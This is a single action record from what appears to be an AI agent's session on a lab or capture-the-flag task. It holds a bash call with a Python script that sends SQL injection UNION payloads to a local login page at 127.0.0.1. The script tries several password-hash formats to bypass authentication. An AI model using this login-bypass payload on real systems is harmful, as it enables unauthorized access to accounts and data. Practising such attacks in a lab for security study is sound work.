# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse\npw='zzz'\nalgos={\n 'md5':hashlib.md5(pw.encode()).hexdigest(),\n 'sha1':hashlib.sha1(pw.encode()).hexdigest(),\n 'sha256':hashlib.sha256(pw.encode()).hexdigest(),\n 'md5md5':hashlib.md5(hashlib.md5(pw.encode()).hexdigest().encode()).hexdigest(),\n 'md5xzz':hashlib.md5(('zzx'+pw).encode()).hexdigest(),\n 'plain':pw,\n}\nfor name,v in algos.items():\n    u=f\"xxx' UNION SELECT 1,'zzz','{v}'-- -\"\n    data=urllib.parse.urlencode({'username':u,'password':pw,'submit':'submit'}).encode()\n    try:\n        r=urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n        print(name, r.read().decode())\n    except Exception as e:\n        print(name,'err',e)\nEOF","timeout":60},"identifier":"union_multi_algo"}
```

